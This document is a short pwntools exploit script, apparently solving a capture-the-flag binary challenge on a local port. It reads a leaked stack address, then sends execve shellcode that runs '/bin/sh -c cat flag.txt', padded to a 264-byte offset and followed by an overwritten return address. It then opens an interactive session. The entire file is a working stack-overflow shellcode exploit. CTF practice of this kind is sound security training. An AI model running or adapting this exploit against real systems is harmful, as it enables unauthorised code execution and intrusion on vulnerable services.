from pwn import *

BINARY = './dist/chall'
elf = context.binary = ELF(BINARY)

HOST = "127.0.0.1"
PORT = 31822

# p = process(BINARY)
p = connect(HOST, PORT)

OFFSET = 264

p.recvuntil(b'0x')
buf_addr = int(p.recvline().strip(), 16)

shellcode = asm(shellcraft.amd64.linux.execve(
    '/bin/sh',
    ['/bin/sh', '-c', 'cat flag.txt'],
    None
))

payload = flat(
        shellcode,
        b'A'*(OFFSET - len(shellcode)),
        buf_addr
)

p.sendlineafter(b'payload: ', payload)
p.interactive()
